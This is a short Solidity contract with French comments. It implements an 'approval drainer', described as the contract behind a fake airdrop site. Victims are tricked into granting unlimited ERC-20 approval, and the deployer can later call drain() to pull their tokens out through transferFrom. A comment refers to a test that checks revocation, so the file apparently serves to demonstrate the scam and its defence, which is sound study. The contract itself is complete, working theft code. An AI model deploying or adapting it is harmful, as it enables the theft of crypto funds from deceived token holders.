// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @title ApprovalDrainer — le contrat caché derrière un faux site d'« airdrop »
/// @dev Le site fait signer à la victime `token.approve(drainer, type(uint256).max)`.
///      Rien ne bouge sur le solde au moment de la signature. Plus tard (une heure,
///      un mois…), l'attaquant appelle drain() : transferFrom utilise l'autorisation,
///      qui n'expire jamais tant que la victime ne la remet pas à 0.
contract ApprovalDrainer {
    address public immutable attacker;

    error NotAttacker();

    constructor() {
        attacker = msg.sender;
    }

    /// @param amount lu hors chaîne par l'attaquant : min(solde, autorisation)
    function drain(IERC20 token, address victim, uint256 amount) external {
        if (msg.sender != attacker) revert NotAttacker();
        // Si la victime a révoqué (approve à 0), le jeton revert avec
        // ERC20InsufficientAllowance : le test le vérifie.
        bool ok = token.transferFrom(victim, attacker, amount);
        require(ok, "transferFrom");
    }
}
